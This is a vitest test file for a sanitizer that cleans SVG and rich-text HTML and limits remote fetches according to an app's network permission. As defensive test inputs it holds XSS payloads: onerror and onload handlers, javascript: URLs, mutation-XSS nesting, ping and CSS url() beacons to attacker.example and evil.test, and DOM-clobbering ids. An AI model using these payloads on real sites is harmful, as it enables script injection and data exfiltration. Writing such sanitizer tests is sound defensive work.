/**
 * Markup sanitization for the components that inject HTML directly.
 *
 * `<Icon svg={…}>` and `<RichTextEditor value={…}>` both take a string and hand
 * it to the DOM. Those strings normally come from a record in XDB or off the
 * sync socket, so they routed around the renderer's tag denylist entirely.
 */

import { describe, it, expect, vi } from 'vitest';
import {
  sanitizeSvg,
  sanitizeRichText,
  isSafeUrl,
  cssResourceReferences,
} from '../src/renderer/sanitize-html';
import { markupUrlJudge } from '../src/runtime/egress-policy';

describe('an SVG in a data: address, in rich text', () => {
  const SVG = 'data:image/svg+xml;base64,PHN2Zy8+';

  it('is one of an image’s candidates, as it is its source', () => {
    expect(sanitizeRichText(`<img src="${SVG}">`)).toContain(`src="${SVG}"`);
    expect(sanitizeRichText(`<img src="a.png" srcset="${SVG} 1x, a.png 2x">`)).toContain(`srcset="${SVG} 1x, a.png 2x"`);
  });

  it('is no link', () => {
    expect(sanitizeRichText(`<a href="${SVG}">x</a>`)).not.toContain('svg+xml');
    expect(sanitizeSvg(`<svg><use href="${SVG}#a"/><a href="${SVG}"><path d="M0 0"/></a></svg>`)).not.toContain('svg+xml');
  });
});

describe('sanitizeSvg', () => {
  it('keeps ordinary icon markup intact', () => {
    const icon =
      '<svg viewBox="0 0 24 24"><path d="M2 2 L20 20"/><circle cx="5" cy="5" r="2"/></svg>';
    const out = sanitizeSvg(icon);
    expect(out).toContain('<path');
    expect(out).toContain('<circle');
    expect(out).toContain('viewBox');
  });

  it('removes an img carrying an onerror handler', () => {
    const out = sanitizeSvg('<img src=x onerror="fetch(\'//evil.test\')">');
    expect(out).not.toMatch(/onerror/i);
    expect(out).not.toMatch(/<img/i);
  });

  it('removes script elements entirely, content and all', () => {
    const out = sanitizeSvg('<svg><script>alert(1)</script><path d="M0 0"/></svg>');
    expect(out).not.toMatch(/alert\(1\)/);
    expect(out).toContain('<path');
  });

  it('strips event handlers from elements it keeps', () => {
    const out = sanitizeSvg('<svg onload="alert(1)"><path d="M0 0" onclick="alert(2)"/></svg>');
    expect(out).not.toMatch(/onload/i);
    expect(out).not.toMatch(/onclick/i);
    expect(out).toContain('<path');
  });

  it('strips javascript: from href and xlink:href', () => {
    const out = sanitizeSvg('<svg><use xlink:href="javascript:alert(1)"/></svg>');
    expect(out).not.toMatch(/javascript:/i);
  });

  it('strips url() from style, which is a beacon', () => {
    const out = sanitizeSvg('<svg><rect style="fill:url(https://evil.test/x)"/></svg>');
    expect(out).not.toMatch(/evil\.test/);
  });

  it('drops a foreignObject wrapper but keeps nothing executable', () => {
    const out = sanitizeSvg(
      '<svg><foreignObject><iframe src="https://evil.test"></iframe></foreignObject></svg>'
    );
    expect(out).not.toMatch(/iframe/i);
    expect(out).not.toMatch(/evil\.test/);
  });
});

describe('sanitizeRichText', () => {
  it('keeps formatting', () => {
    const out = sanitizeRichText('<p>Hello <strong>there</strong> and <em>you</em></p>');
    expect(out).toContain('<strong>there</strong>');
    expect(out).toContain('<em>you</em>');
  });

  it('keeps safe links and images', () => {
    const out = sanitizeRichText('<a href="https://example.com">x</a><img src="/a.png">');
    expect(out).toContain('https://example.com');
    expect(out).toContain('/a.png');
  });

  it('removes the attributes that reach the top layer, above the consent bar', () => {
    // `<a interestfor>` opens a popover on hover with no script at all.
    const out = sanitizeRichText('<a href="#" interestfor="p">hover</a><div id="p" popover="manual">Allow</div>');
    expect(out).not.toMatch(/interestfor|popover/i);
    expect(out).toContain('Allow');
  });

  it('removes scripts and handlers', () => {
    const out = sanitizeRichText('<p onclick="alert(1)">hi</p><script>alert(2)</script>');
    expect(out).not.toMatch(/onclick/i);
    expect(out).not.toMatch(/alert\(2\)/);
    expect(out).toContain('hi');
  });

  it('keeps the text inside a tag it does not allow', () => {
    // Unwrapping rather than deleting: a stray wrapper must not swallow the
    // words the user actually wrote.
    const out = sanitizeRichText('<article>kept</article>');
    expect(out).toContain('kept');
    expect(out).not.toMatch(/<article/i);
  });

  it('strips javascript: links', () => {
    const out = sanitizeRichText('<a href="javascript:alert(1)">click</a>');
    expect(out).not.toMatch(/javascript:/i);
    expect(out).toContain('click');
  });

  it('takes off what the renderer takes off a tag: requests the browser makes itself, and the host’s names', () => {
    // `ping="/x https://…"` was judged as one relative URL and kept, and a
    // click beaconed the second to any host, from an app with no `net`.
    const noNet = markupUrlJudge({ permissions: {} });
    const pinged = sanitizeRichText('<a ping="/x https://attacker.example/t?d=secret" href="/dest">x</a>', noNet);
    expect(pinged).not.toMatch(/ping|attacker/i);
    expect(pinged).toContain('href="/dest"');
    // An element answers to its id as a global of the window: `__TAURI__` was the app's.
    const named = sanitizeRichText('<a id="__TAURI__">x</a><p id="kept">y</p><img name="__x" src="/a.png">');
    expect(named).not.toContain('__');
    expect(named).toContain('id="kept"');
    const svg = sanitizeSvg('<svg id="__proof" xml:base="https://attacker.example/"><path d="M0 0"/></svg>');
    expect(svg).not.toMatch(/__proof|xml:base/);
    expect(sanitizeRichText('<div is="x-y" attributionsrc="https://attacker.example/a">z</div>')).not.toMatch(/\bis=|attributionsrc/);
  });
});

describe('sanitizing what was sanitized', () => {
  // Unwrapping can leave what was inside where the parser reads it another
  // way: a <title> that held elements in a <math> is text once the <math> is
  // gone. The output is what a browser will read, so it is what is returned.
  it.each([
    ['svg', '<math><title><svg onload=alert(1)></math>'],
    ['svg', '<math><title><!-- --><img src=https://evil.test/b></title></math>'],
    ['svg', '<foreignObject><math><title><a/onload=alert(1)><!-- --><a href=javascript:alert(1)>x</a></title></foreignObject>'],
    ['rich', '<math><tr><title a=`b`/><a href=javascript:alert(1)>x</a><!-- --></title>'],
    ['rich', '<section><tr><td>cell</td></tr></section><caption>c</caption>'],
  ])('gives back what it gives back (%s): %s', (mode, input) => {
    const sanitize = mode === 'svg' ? sanitizeSvg : sanitizeRichText;
    const once = sanitize(input);
    expect(sanitize(once)).toBe(once);
  });
});

describe('isSafeUrl', () => {
  it('accepts what apps legitimately use', () => {
    for (const u of [
      'https://example.com',
      'http://192.168.0.2:8080/x',
      '/settings',
      './a.png',
      '#top',
      '?q=1',
      'mailto:a@b.com',
      'tel:+61400000000',
      'blob:http://localhost/abc',
      'data:image/png;base64,AAA',
    ]) {
      expect(isSafeUrl(u), u).toBe(true);
    }
  });

  it('rejects what executes', () => {
    for (const u of [
      'javascript:alert(1)',
      'JaVaScRiPt:alert(1)',
      ' \tjavascript:alert(1)',
      'java\nscript:alert(1)',
      'vbscript:msgbox(1)',
      'data:text/html,<script>alert(1)</script>',
    ]) {
      expect(isSafeUrl(u), u).toBe(false);
    }
  });
});

/**
 * A safe scheme is still a request to somebody's server. Rich text and SVG
 * arrive as strings, never as a URL prop the renderer could judge, so the
 * sanitizer takes the same judge the renderer applies.
 */
/** Whether the browser would fetch or follow `host` from this markup: a URL on a real attribute, not one waiting on a data attribute. */
function reaches(markup: string, host: string): boolean {
  return new RegExp(
    `\\s(?:src|srcset|href|xlink:href|poster|ping)="[^"]*${host.replace('.', '\\.')}`
  ).test(markup);
}

describe("a judge from the bundle's permission", () => {
  const REMOTE = 'https://attacker.example/beacon';
  const pending = markupUrlJudge({ consentPending: true, permissions: { net: { enabled: true } } });
  const noNet = markupUrlJudge({ permissions: {} });
  const scoped = markupUrlJudge({
    permissions: { net: { enabled: true, allowed_hosts: ['cdn.example'] } },
  });

  it('withholds a remote image while consent is pending, and keeps a local one', () => {
    const out = sanitizeRichText(`<img src="${REMOTE}"><img src="/a.png">`, pending);
    expect(reaches(out, 'attacker.example')).toBe(false);
    expect(out).toContain('src="/a.png"');
  });

  it('refuses it outright for a bundle that declares no net', () => {
    expect(reaches(sanitizeRichText(`<img src="${REMOTE}">`, noNet), 'attacker.example')).toBe(
      false
    );
    expect(
      reaches(sanitizeRichText(`<img srcset="/a.png 1x, ${REMOTE} 2x">`, noNet), 'attacker.example')
    ).toBe(false);
  });

  it('holds it to the allowed hosts once net is granted', () => {
    expect(reaches(sanitizeRichText(`<img src="${REMOTE}">`, scoped), 'attacker.example')).toBe(
      false
    );
    expect(
      reaches(sanitizeRichText('<img src="https://cdn.example/a.png">', scoped), 'cdn.example')
    ).toBe(true);
  });

  it('lets a link through once consent is answered, and withholds it while pending', () => {
    expect(
      reaches(sanitizeRichText('<a href="https://example.com">x</a>', noNet), 'example.com')
    ).toBe(true);
    expect(
      reaches(sanitizeRichText('<a href="https://example.com">x</a>', pending), 'example.com')
    ).toBe(false);
  });

  it('judges an SVG use reference as a fetch, not a link', () => {
    expect(
      reaches(sanitizeSvg(`<svg><use href="${REMOTE}#i"/></svg>`, noNet), 'attacker.example')
    ).toBe(false);
    expect(sanitizeSvg('<svg><use href="#i"/></svg>', noNet)).toContain('href="#i"');
  });

  it('is not needed for the scheme check, which stands on its own', () => {
    expect(sanitizeRichText('<a href="javascript:alert(1)">x</a>', noNet)).not.toContain(
      'javascript:'
    );
  });

  it('keeps a withheld URL waiting on the element, and puts it back once allowed', () => {
    // An editor reads its value out of the DOM it was given, so a URL that
    // was simply removed would be gone from what the app saves.
    const withheld = sanitizeRichText(`<img src="${REMOTE}">`, pending);
    expect(withheld).not.toMatch(/ src=/);
    expect(withheld).toContain(`data-softn-withheld-src="${REMOTE}"`);
    const allowed = markupUrlJudge({ permissions: { net: { enabled: true } } });
    const restored = sanitizeRichText(withheld, allowed);
    expect(restored).toContain(`src="${REMOTE}"`);
    expect(restored).not.toContain('data-softn-withheld');
    // Without a judge — a host that is not enforcing — it is restored too.
    expect(sanitizeRichText(withheld)).toContain(`src="${REMOTE}"`);
  });

  it('does not let a stale stash write over a live attribute', () => {
    const out = sanitizeRichText(`<img src="/live.png" data-softn-withheld-src="${REMOTE}">`);
    expect(out).toContain('src="/live.png"');
    expect(out).not.toContain('attacker.example');
  });

  it('judges a withheld URL as it would judge the attribute it came from', () => {
    const smuggled =
      '<img data-softn-withheld-src="javascript:alert(1)"><img data-softn-withheld-onerror="x">';
    const out = sanitizeRichText(smuggled);
    expect(out).not.toContain('javascript:');
    expect(out).not.toContain('withheld-onerror');
    expect(
      reaches(
        sanitizeRichText(`<img data-softn-withheld-src="${REMOTE}">`, noNet),
        'attacker.example'
      )
    ).toBe(false);
  });
});

describe('a style that loads something', () => {
  const REMOTE = 'https://attacker.example/beacon';

  it('is dropped whatever spelling the fetch uses', () => {
    for (const style of [
      `background:url(${REMOTE})`,
      `background:URL(${REMOTE})`,
      `background:IMAGE-SET("${REMOTE}" 1x)`,
      `background:\\75rl(${REMOTE})`,
      `background:u/**/rl(${REMOTE})`,
    ]) {
      expect(sanitizeRichText(`<p style='${style}'>x</p>`), style).not.toContain(
        'attacker.example'
      );
    }
  });

  it('leaves a style that loads nothing alone', () => {
    expect(sanitizeRichText('<p style="color:red">x</p>')).toContain('color:red');
  });
});

describe('cssResourceReferences', () => {
  it('finds every spelling of a fetch', () => {
    expect(cssResourceReferences('url(a.png)').urls).toEqual(['a.png']);
    expect(cssResourceReferences('URL( "a.png" )').urls).toEqual(['a.png']);
    expect(cssResourceReferences('image-set("a.png" 1x, "b.png" 2x)').urls).toEqual([
      'a.png',
      'b.png',
    ]);
    expect(cssResourceReferences('image-set(url(a.png) 1x)').urls).toEqual(['a.png']);
    expect(cssResourceReferences('u/**/rl(a.png)').urls).toEqual(['a.png']);
    expect(cssResourceReferences('url("a?x=(1)")').urls).toEqual(['a?x=(1)']);
    expect(cssResourceReferences('src("f.woff2") format("woff2")').urls).toEqual(['f.woff2']);
  });

  it('is opaque about escapes beside a call and a function that never closes', () => {
    expect(cssResourceReferences('\\75rl(a.png)').opaque).toBe(true);
    expect(cssResourceReferences('url("https://x').opaque).toBe(true);
    expect(cssResourceReferences('color: red')).toEqual({ urls: [], opaque: false });
    // An escape with no call anywhere near it is only a character.
    expect(cssResourceReferences('"\\201C"')).toEqual({ urls: [], opaque: false });
  });
});

// sanitizedToRest checks its output again until it reads back as itself; one
// that still changed after the last pass was returned, unchecked as the
// browser would read it, which is the shape mutation XSS needs.
describe('markup that never reads back as itself', () => {
  it('is refused rather than returned unchecked', () => {
    let pass = 0;
    class Drifting extends DOMParser {
      parseFromString(text: string, type: DOMParserSupportedType): Document {
        const doc = super.parseFromString(text, type);
        doc.body.appendChild(doc.createTextNode(String(pass++)));
        return doc;
      }
    }
    vi.stubGlobal('DOMParser', Drifting);
    try {
      expect(sanitizeRichText('<b>x</b>')).toBe('');
      expect(sanitizeSvg('<svg><path d="M0 0"/></svg>')).toBe('');
    } finally {
      vi.unstubAllGlobals();
    }
  });
});